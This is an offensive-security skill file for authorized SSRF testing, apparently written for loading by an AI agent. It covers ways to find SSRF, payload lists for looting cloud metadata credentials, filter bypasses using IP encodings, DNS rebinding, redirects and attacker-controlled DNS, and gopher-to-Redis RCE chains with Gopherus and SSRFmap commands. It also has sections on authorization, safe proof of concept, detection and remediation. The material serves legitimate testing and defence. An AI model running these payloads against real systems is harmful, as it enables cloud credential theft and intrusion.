---
name: godmode-ssrf
description: "Server-side request forgery for authorized web and API testing: detect and exploit full-read, blind, and semi-blind SSRF to reach internal services and cloud metadata. Covers cloud IMDS looting (AWS IMDSv1 and IMDSv2 token dance, GCP, Azure, DigitalOcean, Alibaba), allowlist/denylist bypass (IP encoding, decimal/octal/IPv6, DNS rebinding, redirect chains, URL-parser confusion), alternative schemes (gopher, file, dict, ftp, ldap), blind SSRF via OAST, and SSRF→RCE pivots (Redis/gopher, internal admin panels, unauth internal APIs). Load when any user-controllable value becomes a server-side request — URLs, webhooks, PDF/SVG/image fetchers, file imports, link previews, XML/SAML parsers, or API callbacks."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API / Cloud workload"
severity: critical
difficulty: intermediate
triggers:
  - "ssrf"
  - "server-side request forgery"
  - "blind ssrf"
  - "cloud metadata"
  - "imds"
  - "169.254.169.254"
  - "dns rebinding"
  - "gopher ssrf"
  - "webhook ssrf"
  - "url fetch vulnerability"
tags:
  - ssrf
  - web
  - cloud
  - owasp-top-10
mitre:
  - T1190
  - T1552.005
  - T1535
cwe:
  - CWE-918
  - CWE-611
owasp:
  - "A10:2021"
  - "A01:2025"
  - "API7:2023"
  - "WSTG-INPV-19"
capec:
  - CAPEC-664
tools:
  - burp-suite
  - interactsh
  - ssrfmap
  - gopherus
  - collaborator
  - dnsrebind
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-xxe
  - godmode-rce
  - godmode-sqli
  - godmode-waf-bypass
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Server-side request forgery (SSRF)"
    url: "https://portswigger.net/web-security/ssrf"
    kind: docs
  - title: "PortSwigger Web Security Academy — Blind SSRF"
    url: "https://portswigger.net/web-security/ssrf/blind"
    kind: docs
  - title: "OWASP WSTG — Testing for Server-Side Request Forgery (WSTG-INPV-19)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery"
    kind: standard
  - title: "PayloadsAllTheThings — Server Side Request Forgery"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/README.md"
    kind: research
  - title: "AWS — Use IMDSv2 (session-oriented requests)"
    url: "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html"
    kind: docs
  - title: "Assetnote — Blind SSRF chains"
    url: "https://blog.assetnote.io/2021/01/13/blind-ssrf-chains/"
    date: "2021-01"
    kind: research
  - title: "Gopherus — gopher payload generator for SSRF→RCE"
    url: "https://github.com/tarunkant/Gopherus"
    kind: tool
  - title: "NVD — CVE-2024-29415 (node 'ip' SSRF via non-standard IP representations)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-29415"
    date: "2024-05"
    kind: cve
  - title: "GHSA-gp2f-7wcm-5fhx — Craft CMS SSRF filter bypass via DNS rebinding"
    url: "https://osv.dev/vulnerability/GHSA-gp2f-7wcm-5fhx"
    date: "2026-02"
    kind: advisory
  - title: "F5 Labs / CSO — SSRF campaigns targeting AWS EC2 metadata credentials"
    url: "https://www.csoonline.com/article/3959148/hackers-attempted-to-steal-aws-credentials-using-ssrf-flaws-within-hosted-sites.html"
    date: "2025-03"
    kind: blog
  - title: "Truffle Security — Bypassing SSRF protections to reach cloud metadata"
    url: "https://trufflesecurity.com/research/vulnerability-research/bypassing-ssrf-protections-cloud-metadata"
    date: "2025"
    kind: research
  - title: "Intigriti — Exploiting PDF generators: finding SSRF in PDF generators"
    url: "https://intigriti.com/researchers/blog/hacking-tools/exploiting-pdf-generators-a-complete-guide-to-finding-ssrf-vulnerabilities-in-pdf-generators"
    kind: research
  - title: "VulnCheck — Monsta FTP SSRF IPv6 blocklist bypass"
    url: "https://www.vulncheck.com/blog/monsta-ftp-ssrf-ipv6-blocklist-bypass"
    kind: research
  - title: "Miggo / NVD — CVE-2026-27127 (Craft CMS DNS-rebinding bypass of CVE-2025-68437 SSRF fix)"
    url: "https://www.miggo.io/vulnerability-database/cve/CVE-2026-27127"
    date: "2026-02"
    kind: cve
  - title: "DEF CON 27 — Ben Sadeghipour & Cody Brocious: Owning the Clout through SSRF and PDF generators"
    url: "https://www.slideshare.net/slideshow/def-con-27-ben-sadeghipour-owning-the-clout-through-ssrf-and-pdf-generators/231811007"
    date: "2019-08"
    kind: talk
  - title: "Searchlight Cyber (Shubham Shah) — Novel SSRF technique involving HTTP redirect loops"
    url: "https://slcyber.io/research-center/novel-ssrf-technique-involving-http-redirect-loops/"
    date: "2025-06-23"
    kind: research
  - title: "flomb — Playing with HTTP/2 CONNECT (internal port scanning and tunnelling via proxies)"
    url: "https://blog.flomb.net/posts/http2connect/"
    date: "2025-09-15"
    kind: research
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2025 (#3 redirect loops, #9 HTTP/2 CONNECT)"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2025"
    date: "2026-02-05"
    kind: research
  - title: "Orange Tsai — A New Era of SSRF: Exploiting URL Parsers in Trending Programming Languages (Black Hat USA 2017)"
    url: "https://cheatsheetseries.owasp.org/assets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet_Orange_Tsai_Talk.pdf"
    date: "2017-07"
    kind: talk
  - title: "Alibaba Cloud — ECS instance metadata (100.100.100.200, security hardening mode token)"
    url: "https://www.alibabacloud.com/help/en/ecs/user-guide/view-instance-metadata/"
    date: "2026-12"
    kind: docs
  - title: "Google Cloud — v0.1 and v1beta1 metadata server endpoints shut down 2020-09-30"
    url: "https://docs.cloud.google.com/compute/docs/deprecations/v0.1-v1beta1-metadata-server"
    date: "2020-09-30"
    kind: docs
  - title: "AWS — Transition to IMDSv2 (MetadataNoToken / MetadataNoTokenRejected CloudWatch metrics)"
    url: "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-transition-to-version-2.html"
    date: "2026-12"
    kind: docs
  - title: "AWS — VPC flow log limitations (traffic to 169.254.169.254 is not captured)"
    url: "https://docs.aws.amazon.com/vpc/latest/userguide/flow-logs-limitations.html"
    date: "2026-12"
    kind: docs
  - title: "AWS GuardDuty — IAM finding types (InstanceCredentialExfiltration.OutsideAWS / InsideAWS)"
    url: "https://docs.aws.amazon.com/guardduty/latest/ug/guardduty_finding-types-iam.html"
    date: "2026-12"
    kind: docs
  - title: "CODE BLUE 2025 — Vladimir Tokarev: Chaining SSRFs for tenant compromise in Azure (CVE-2025-29972, Spray&Pray4Bind)"
    url: "https://codeblue.jp/en/program/time-table/day2-t1-03"
    date: "2025-11"
    kind: talk
---

# Server-Side Request Forgery — Offensive Testing Methodology

SSRF turns the server into your proxy: you make *it* send HTTP(S) (or gopher/file/dict/…) requests to destinations it trusts and you don't normally reach — internal services, the cloud metadata endpoint, link-local addresses, admin panels on localhost. In cloud estates the crown jewel is the **instance metadata service (IMDS)**, where a successful fetch yields temporary IAM credentials. Full-read SSRF is easy; the real engagement work is **blind** SSRF, **allowlist bypass**, and turning read into **RCE**.

> **Authorization:** Only drive server-side requests to destinations within scope. Hitting live internal services (databases, admin panels, cloud metadata on a production workload) can mutate state or expose credentials — prefer read-only probes, use OAST for blind confirmation, and get explicit approval before exfiltrating cloud credentials or pivoting to RCE. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find request-making features:** URL inputs, webhooks, "fetch from URL" imports, PDF/HTML-to-image renderers, SVG/XML parsers, link unfurlers, SSO/OIDC discovery URLs, image proxies, SSRF-via-XXE.
2. **Classify the channel:** full response returned (easy), partial/error-only (semi-blind), or no response at all (blind → OAST).
3. **Prove outbound control** to your collaborator; then pivot inward (`127.0.0.1`, `localhost`, internal ranges, cloud metadata IP).
4. **Defeat filters** (encoding, DNS rebinding, redirects, scheme tricks) when direct internal hits are blocked.
5. **Escalate:** loot cloud IMDS creds, reach internal admin/unauth APIs, or chain gopher→Redis/other for RCE.
6. **Prove impact safely** and report with network-layer remediation.

---

## Reconnaissance & Surface Mapping

```text
# Obvious sinks
?url=  ?uri=  ?path=  ?dest=  ?redirect=  ?next=  ?feed=  ?host=  ?to=  ?img=  ?callback=
POST {"webhook":"https://..."}  {"avatar_url":"..."}  {"import_from":"..."}
# Non-obvious sinks (high value, often unvalidated)
PDF/screenshot generators (wkhtmltopdf/headless Chrome), image/SVG processors (ImageMagick),
XML/SAML/SOAP parsers (XXE->SSRF), OIDC/SAML metadata & JWKS URLs, RSS/Atom importers,
"test connection" buttons (DB/SMTP/LDAP host fields), proxy/CORS-anywhere endpoints.
```

Set the host/path to your collaborator and watch for the callback — it tells you the exact client (library, version in `User-Agent`), whether redirects are followed, and whether DNS is resolved server-side.

---

## Detection & Triage

### Prove outbound, then pivot

```text
# 1. outbound control (works even when the response is not shown)
url=https://<id>.oast.site/            -> DNS + HTTP hit = SSRF confirmed
# 2. loopback / internal
url=http://127.0.0.1/                   url=http://localhost/
url=http://127.0.0.1:6379/             (port-scan internal services by timing/response diff)
url=http://169.254.169.254/            (cloud metadata — see below)
```

Decision tree:

- **Full response returned** → full-read SSRF. Enumerate internal hosts/ports via response differences; read metadata directly.
- **Different status/latency for open vs closed internal ports** → semi-blind internal **port scanner**; map the internal network.
- **No response, but OAST callback fires** → **blind** SSRF. Use it for internal port scan (callback vs no callback) and metadata exfil via gopher/redirect where possible.
- **No callback at all** → likely not SSRF, or egress fully filtered; try alternative schemes and DNS rebinding before giving up.

---

## Exploitation

### Cloud metadata (the highest-value target)

```text
# AWS IMDSv1 (no token — if reachable, instant creds)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/        # list role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>  # AccessKeyId/SecretAccessKey/Token
http://169.254.169.254/latest/user-data                                  # often secrets/bootstrap

# AWS IMDSv2 (token required). You need an SSRF that can send a PUT with a custom header,
# OR a second request reusing the token. Full-read SSRF that controls method+headers:
PUT http://169.254.169.254/latest/api/token   Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
# then GET with  X-aws-ec2-metadata-token: <token>
# IMDSv2 defeats most GET-only SSRF — note that as the control that saved them.

# GCP (requires the Metadata-Flavor header → needs header control or gopher)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  Header: Metadata-Flavor: Google
# Azure (requires Metadata: true header)
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
  Header: Metadata: true
# DigitalOcean / Oracle use 169.254.169.254; Alibaba Cloud uses 100.100.100.200
http://169.254.169.254/metadata/v1/            # DigitalOcean
http://100.100.100.200/latest/meta-data/       # Alibaba Cloud (hardening mode: PUT /latest/api/token with
                                               # X-aliyun-ecs-metadata-token-ttl-seconds, then X-aliyun-ecs-metadata-token)
```

GCP's `v1beta1`/`v0.1` endpoints (which did not need the header) were shut down on 2020-09-30; do not report them as a bypass.

If the service enforces **IMDSv2** and your SSRF can't set headers / do the PUT token dance, metadata is effectively protected — document that as the mitigating control. Where you *can* control headers (or use gopher to craft a raw request), IMDSv2 falls.

### Allowlist / denylist bypass

When `127.0.0.1`/`169.254.169.254`/internal ranges are blocked, defeat the parser or the resolver:

```text
# Alternative IP encodings of 127.0.0.1 / 169.254.169.254
http://127.1/                 http://0/                  http://0.0.0.0/
http://2130706433/            (decimal)                  http://0x7f000001/   (hex)
http://0177.0.0.1/            (octal)                    http://127.0.0.1.nip.io/
http://[::1]/   http://[::ffff:127.0.0.1]/   http://[0:0:0:0:0:ffff:7f00:1]/   (IPv6)
http://169.254.169.254 -> http://0251.0376.0251.0376/   (octal)  http://2852039166/ (decimal)
# Non-standard reps that fooled CWE-918 libraries (e.g. node 'ip' CVE-2024-29415)
# "Fake" host that resolves to internal, or credential/host confusion:
http://expected-host.com@169.254.169.254/        http://169.254.169.254#expected-host.com/
http://169.254.169.254%2f%2e%2e/                 (path/parser confusion)
# Attacker-controlled DNS that resolves to an internal IP
http://metadata.attacker.com/   (A record -> 169.254.169.254)
```

### DNS rebinding (TOCTOU between validation and fetch)

The classic modern bypass: the app resolves the hostname to validate it (gets a public IP, passes), then resolves **again** when fetching (your DNS server now answers with `169.254.169.254`). Any app that doesn't pin the validated IP is vulnerable — this is exactly the Craft CMS `GHSA-gp2f-7wcm-5fhx` class.

```text
# Use a rebinding service or your own authoritative DNS with a 0-TTL record
http://<pub-ip>.<internal-ip>.rbndr.us/      # rebinds between two A records
http://7f000001.c0a80001.rbndr.us/           # 127.0.0.1 <-> 192.168.0.1
# Confirm: same hostname validated OK, then the fetch lands internally.
```

### Redirect-based bypass

If the fetcher **follows redirects**, host a redirector that validates clean but 302s to the internal target:

```text
# your endpoint responds: 302 Location: http://169.254.169.254/latest/meta-data/
url=https://your-redirector.test/go
# 30x to gopher:// sometimes survives naive http(s)-only allowlists
```

### Alternative schemes → beyond HTTP

```text
file:///etc/passwd                 file:///proc/self/environ      # local file read (if scheme allowed)
dict://127.0.0.1:6379/info                                        # banner-grab / simple interaction
ftp://127.0.0.1/                   ldap://127.0.0.1/
gopher://127.0.0.1:6379/_<raw redis protocol>                     # arbitrary TCP bytes -> RCE pivots
```

`gopher://` is the SSRF→RCE workhorse: it lets you send arbitrary bytes to a TCP port, so you can speak Redis/FastCGI/SMTP/memcached/etc. directly.

### SSRF → RCE pivots

```bash
# Generate a gopher payload for an internal Redis (write a cron job / SSH key / module)
gopherus --exploit redis          # Gopherus is Python 2 (#!/usr/bin/python2); run it in a py2 env/container
# -> gopher://127.0.0.1:6379/_<url-encoded RESP commands>  (paste into the SSRF url param)
# Automated internal exploitation
python3 ssrfmap.py -r request.txt -p url -m redis,readfiles,portscan
```

Common chains: gopher→**Redis** (write webshell to web root, inject SSH key, or load a malicious module); SSRF→internal **admin panel** with no auth from localhost; SSRF→internal **unauth API** (metrics/actuator/debug endpoints, e.g. Spring Boot `/actuator/env` leaking secrets); SSRF→**XXE** or vice-versa. Gate RCE steps behind explicit approval.

---

## Payload Arsenal

High-signal selection below. The **exhaustive set** — the full AWS/GCP/Azure/OCI/DO/Alibaba/Kubernetes metadata dances, every IP-encoding and parser-confusion variant, all schemes (gopher/dict/file/ftp/ldap/tftp), DNS-rebinding recipes, PDF/headless-Chrome/SVG sink payloads, and gopher protocol strings for Redis/FastCGI/SMTP/memcached/MySQL — is in [`arsenal.md`](arsenal.md). Classify the channel (full-read / semi-blind / blind) and confirm the client's behaviour (from the OAST `User-Agent`) before choosing.

```text
# 1. CONFIRM outbound control (works even when the response is hidden)
http://<id>.oast.site/            http://<id>.oast.site:80/       # DNS + HTTP = SSRF

# 2. INTERNAL pivot
http://127.0.0.1/   http://localhost/   http://[::1]/   http://127.0.0.1:6379/

# 3. AWS metadata — IMDSv1 (instant creds if reachable)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
http://169.254.169.254/latest/user-data
# AWS IMDSv2 token dance (needs method + header control, or gopher)
PUT http://169.254.169.254/latest/api/token   -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'
GET http://169.254.169.254/latest/meta-data/… -H 'X-aws-ec2-metadata-token: <token>'

# 3b. GCP (header required) / Azure (header required)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  -H 'Metadata-Flavor: Google'
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
  -H 'Metadata: true'
# other clouds
http://169.254.169.254/metadata/v1/            # DigitalOcean
http://100.100.100.200/latest/meta-data/       # Alibaba

# 4. FILTER BYPASS (encodings of 127.0.0.1 / 169.254.169.254)
http://127.1/   http://0/   http://2130706433/   http://0x7f000001/   http://0177.0.0.1/
http://127.0.0.1.nip.io/   http://[::ffff:169.254.169.254]/   http://a@169.254.169.254/
http://169.254.169.254#@expected-host.com/      http://2852039166/   (169.254.169.254 decimal)

# 5. SCHEMES → beyond HTTP
file:///etc/passwd      dict://127.0.0.1:6379/info      gopher://127.0.0.1:6379/_<RESP bytes>
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify versions against vendor advisories before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-06 | **Redirect-loop response disclosure** (Shah; #3 of PortSwigger Top 10 2025) | blind SSRF in apps that handle redirects themselves (libcurl bindings in the case studied) | A redirect chain that steps through 3xx codes (301 upward, then 302 → final URL) made the app print the whole chain, including the internal 200 body; 305+ triggered it. Try when a blind SSRF returns errors only for non-200 — Searchlight Cyber 2025-06-23 |
| 2025-09 | **HTTP/2 CONNECT port scanning and tunnelling** (flomb; #9 of Top 10 2025) | proxies that accept HTTP/2 CONNECT to arbitrary targets (Envoy `allow_connect`, Apache `AllowCONNECT` + h2c) | `:method CONNECT`, `:authority host:port` per stream; `:status 200` = open, 503 + RST_STREAM = closed; many probes multiplexed on one connection; tool `http2ConnTun` — flomb 2025-09-15 |
| 2026-02 | **CVE-2026-27127** Craft CMS GraphQL asset SSRF: DNS check separate from fetch (rebinding) | Craft 4.5.0-RC1 to < 4.16.19, 5.0.0-RC1 to < 5.8.23 | Bypass of the CVE-2025-68437 fix (GHSA-gp2f-7wcm-5fhx); pin the resolved IP — CVE record |
| 2026-01 | **CVE-2025-68437** Craft CMS GraphQL `save_<Volume>_Asset` `_file` URL SSRF | Craft 4.0.0-RC1 to < 4.16.17, 5.0.0-RC1 to < 5.8.21 | CVE record |
| 2026-06 | **CVE-2026-54353** Budibase SSRF blacklist bypass via DNS rebinding | Budibase < 3.39.9 (automation permission) | Hostname checked before the socket connects — CVE record |
| 2025-11 | **Spray&Pray4Bind** DNS rebinding built to beat resolver caching (Azure CVE-2025-29972) | Azure Storage Resource Provider SSRF; technique generalizes | CODE BLUE 2025, Vladimir Tokarev |
| 2025-07 | **CVE-2025-51591** Pandoc fetches iframe sources during HTML conversion | Pandoc 3.6.4 | Reaches IMDS/internal hosts when untrusted HTML is converted; record notes users dispute it as expected behaviour — use `--sandbox` — CVE record |
| 2025 | **IPv4-mapped IPv6 blocklist bypass** (Monsta FTP) | denylists that only model IPv4 | `::ffff:169.254.169.254`; fix added a post-connect recheck — VulnCheck |
| 2025 | **Reaching cloud metadata past SSRF protections** | framework-level SSRF guards | Truffle Security write-up (page could not be re-read on 2026-12-31; treat specifics as reported) |
| 2025-03 | **In-the-wild IMDSv1 credential harvesting via site SSRF** | EC2 workloads still on IMDSv1 | F5 Labs / CSO |
| 2024-05 | **CVE-2024-29415** node `ip` `isPublic()` misclassifies `127.1`, `01200034567`, `::fFFf:127.0.0.1` | `ip` <= 2.0.1 | Incomplete fix of CVE-2023-42282 — CVE record |
| 2024-02 | **CVE-2024-0455** AnythingLLM web scraper reaches `169.254.169.254` | AnythingLLM < 1.0.0 | CVE record |
| ongoing | **PDF / headless-Chrome / SVG renderers as SSRF sinks** | wkhtmltopdf, HeadlessChrome, Gotenberg, ImageMagick | Intigriti / DEF CON 27 |
| ongoing | **Blind SSRF → RCE via gopher** | internal Redis/FastCGI | Gopherus (Python 2), SSRFmap (Python 3.12+) — Assetnote |

All CVE rows were checked against cvelistV5 records on 2026-12-31.

Prefer the vendor advisory for CVE-specific claims; never invent CVE numbers.

---

## Bypass Playbook

Each bypass is tied to the defense it defeats. The **full playbook** — every IP-encoding table, parser-confusion matrix, DNS-rebinding recipes (incl. caching-defeating variants), redirect chains, scheme tricks, and IPv6/mapped-address bypasses — is in [`bypasses.md`](bypasses.md). Match each to the observed client/library (from the OAST `User-Agent`) rather than spraying. Cross-surface WAF evasion lives in `godmode-waf-bypass`.

| Defense in place | Bypass class |
|---|---|
| Denylist of `127.*`/`169.254.*`/RFC1918 (string match) | alt IP encodings (decimal/octal/hex/IPv6), short forms (`127.1`, `0`), `nip.io`/`sslip.io` |
| Denylist that only models IPv4 | IPv4-mapped IPv6 `[::ffff:169.254.169.254]`, `[::1]`, IPv6 shorthand (Monsta FTP class) |
| URL-parser validates host, client dials differently | credential-in-URL `a@169.254.169.254`, `#`/`\`/`%2f` confusion, parser desync |
| Resolve-then-validate (no IP pin) | **DNS rebinding** (0-TTL / rotating A records); caching-defeat variants (Spray&Pray4Bind) |
| http(s)-only allowlist, follows redirects | redirector returns `302 Location: http://169.254.169.254/…` or `gopher://` |
| GET-only SSRF vs **IMDSv2** | header/method control, gopher raw request, or a proxy/sidecar that adds the token for you; a hop limit > 1 lets the token cross a container hop |
| Blind, non-200 only reflected | redirect loop through 3xx codes so the app prints the chain (Shah 2025) |
| Egress firewall, but an HTTP/2 reverse proxy accepts CONNECT | per-stream `CONNECT host:port` scanning/tunnelling (flomb 2025) |
| Scheme blocklist | case variation (`GopHer://`), redirect downgrade to `gopher:`/`file:` |
| Allowlist of a trusted domain | open-redirect on the allowlisted host → chains to internal |

---

## Proving Impact (Safe PoC)

- **Blind:** a single DNS/HTTP callback to your collaborator with a unique subdomain proves server-side request control — enough for a finding.
- **Internal reach:** fetch a benign internal page (e.g. an internal health-check or a 401 from an internal admin panel) and screenshot the differential — proves the pivot without touching data.
- **Cloud metadata:** retrieve a **non-sensitive** metadata field first (`instance-id`, `ami-id`). Only pull IAM credentials with explicit approval, and if you do, **redact** the secret in the report and note that the role name + confirmed reachability already proves criticality. Never use looted creds to act in the account unless the ROE authorizes it.
- **Gopher/RCE:** demonstrate with a benign command (write a timestamped canary file, `id` to a log) rather than a destructive payload.

---

## Detection / Defender View

- **In logs:** outbound requests from app servers to `169.254.169.254`/`metadata.google.internal`/link-local/RFC1918 addresses; requests to `*.oast.site`/`*.rbndr.us`/`nip.io`; URL params containing IPs, `@`, `gopher:`, `file:`, decimal/hex hosts; many sequential internal ports (SSRF port scan).
- **Signatures/queries:** CRS SSRF rules; egress proxy logs showing app→metadata hits. AWS has no per-request IMDS access log and **VPC flow logs do not capture traffic to 169.254.169.254** (AWS flow-log limitations). Use instead: the CloudWatch **`MetadataNoToken`** metric (IMDSv1 calls; should be 0) and **`MetadataNoTokenRejected`** (IMDSv1 attempts after `HttpTokens=required`), host EDR or eBPF telemetry for the process that connects to 169.254.169.254, and container/proxy logs where a sidecar fronts IMDS.
- **Hunt:** GuardDuty **`UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS`** / **`.InsideAWS`** (instance-role creds used from an external IP or another account); CloudTrail calls by the instance role from unexpected source IPs; a workload resolving one hostname twice with different answers (rebinding); long 3xx chains from one fetch (redirect-loop probing); HTTP/2 CONNECT streams on reverse proxies.

## Remediation

- **Enforce IMDSv2** (`aws ec2 modify-instance-metadata-options --http-tokens required`; account default via `modify-instance-metadata-defaults`) after `MetadataNoToken` reaches 0. Keep the PUT hop limit at 1 unless containers need 2, so the token does not cross an extra hop. On Alibaba Cloud use security hardening (token) mode.
- **Default-deny egress:** block app workloads from reaching `169.254.169.254`/link-local and arbitrary internal ranges at the network/metadata-proxy layer.
- **Validate then pin:** resolve the hostname once, validate the *resolved IP* against a denylist (loopback, link-local, RFC1918, metadata), and **connect to that exact IP** — kills DNS rebinding. Re-validate after every redirect, or disable redirect following.
- **Allowlist destinations** (schemes = http/https only; host = explicit allowlist) rather than denylisting; reject `gopher/file/dict/ftp/ldap`. Cap redirects (or disable them) and never echo intermediate redirect responses to the user. Disable HTTP/2 and HTTP/1 CONNECT on reverse proxies unless required, and restrict CONNECT targets.
- **Least-privilege IAM** on the instance role so even looted creds are low-impact; short credential TTLs.
- Treat SSRF-adjacent parsers (XML/SVG/PDF) as request-makers and apply the same controls (`godmode-xxe`).

## Engagement Cheatsheet

```bash
# 1. confirm outbound
url=https://<id>.oast.site/        -> callback = SSRF
# 2. pivot internal + metadata
url=http://127.0.0.1/   url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
# 3. bypass filters
http://2130706433/   http://127.0.0.1.nip.io/   http://a@169.254.169.254/   DNS-rebind rbndr.us
# 4. escalate
gopherus --exploit redis   # Python 2 tool        python3 ssrfmap.py -r req.txt -p url -m redis,portscan
# 5. prove safely (benign metadata field / canary), report with IMDSv2 + egress remediation
```

## Pitfalls & OPSEC

- Blind SSRF that only errors on non-200: before giving up, try a redirect chain through 3xx codes (305 and up) to see whether the app prints the chain (Shah 2025).
- **IMDSv2** silently defeats GET-only SSRF — don't report "metadata unreachable" without trying the PUT-token path / header control / gopher.
- Many fetchers **don't follow redirects** or strip non-http schemes — confirm client behavior from the OAST `User-Agent` before relying on 30x/gopher.
- DNS rebinding needs a **short/zero TTL** and sometimes multiple attempts to win the race; some resolvers cache or pin — retry and vary.
- Internal port scans via timing are noisy and slow; keep them tight and in-scope.
- Looting real IAM credentials is high-impact and may be out of safe scope — confirm authorization, redact, and never pivot into the account without ROE sign-off.
- SSRF through PDF/image/XML processors may run as a different (often more privileged) service account — note the execution context.

## Key References

- CWE-918 (SSRF), CWE-611 (XXE→SSRF); OWASP A10:2021 (merged into A01:2025 Broken Access Control), API7:2023; WSTG-INPV-19; CAPEC-664; ATT&CK T1190, T1552.005, T1535.
- PortSwigger Web Security Academy — SSRF and Blind SSRF — https://portswigger.net/web-security/ssrf
- OWASP WSTG — Testing for SSRF — https://owasp.org
- PayloadsAllTheThings — Server Side Request Forgery — https://github.com/swisskyrepo/PayloadsAllTheThings
- AWS — IMDSv2 docs — https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html
- Assetnote — Blind SSRF chains — https://blog.assetnote.io/2021/01/13/blind-ssrf-chains/
- Gopherus / SSRFmap — gopher & automated SSRF exploitation — https://github.com/tarunkant/Gopherus
- Truffle Security — Bypassing SSRF protections to reach cloud metadata (2025)
- Intigriti — Exploiting PDF generators (SSRF); DEF CON 27 — Owning the Clout through SSRF & PDF generators
- VulnCheck — Monsta FTP SSRF IPv6 blocklist bypass
- CVEs — CVE-2024-29415, CVE-2024-0455, CVE-2025-51591, CVE-2025-29972 (Azure), CVE-2025-68437 and CVE-2026-27127 / GHSA-gp2f-7wcm-5fhx (Craft CMS), CVE-2026-54353 (Budibase) — see NVD/OSV
- Companion files in this skill folder: `arsenal.md` (full metadata dances + schemes + gopher strings), `bypasses.md` (full filter/rebinding/redirect bypasses)
- Shah — SSRF redirect loops (2025-06-23) — https://slcyber.io/research-center/novel-ssrf-technique-involving-http-redirect-loops/
- flomb — HTTP/2 CONNECT (2025-09-15) — https://blog.flomb.net/posts/http2connect/
- Orange Tsai — A New Era of SSRF (2017) — https://cheatsheetseries.owasp.org/assets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet_Orange_Tsai_Talk.pdf
- AWS — IMDSv2 transition metrics — https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-transition-to-version-2.html ; flow-log limitations — https://docs.aws.amazon.com/vpc/latest/userguide/flow-logs-limitations.html ; GuardDuty IAM findings — https://docs.aws.amazon.com/guardduty/latest/ug/guardduty_finding-types-iam.html
- Alibaba Cloud — ECS metadata — https://www.alibabacloud.com/help/en/ecs/user-guide/view-instance-metadata/ ; GCP v1beta1 shutdown — https://docs.cloud.google.com/compute/docs/deprecations/v0.1-v1beta1-metadata-server
- CODE BLUE 2025 — Tokarev, Spray&Pray4Bind — https://codeblue.jp/en/program/time-table/day2-t1-03
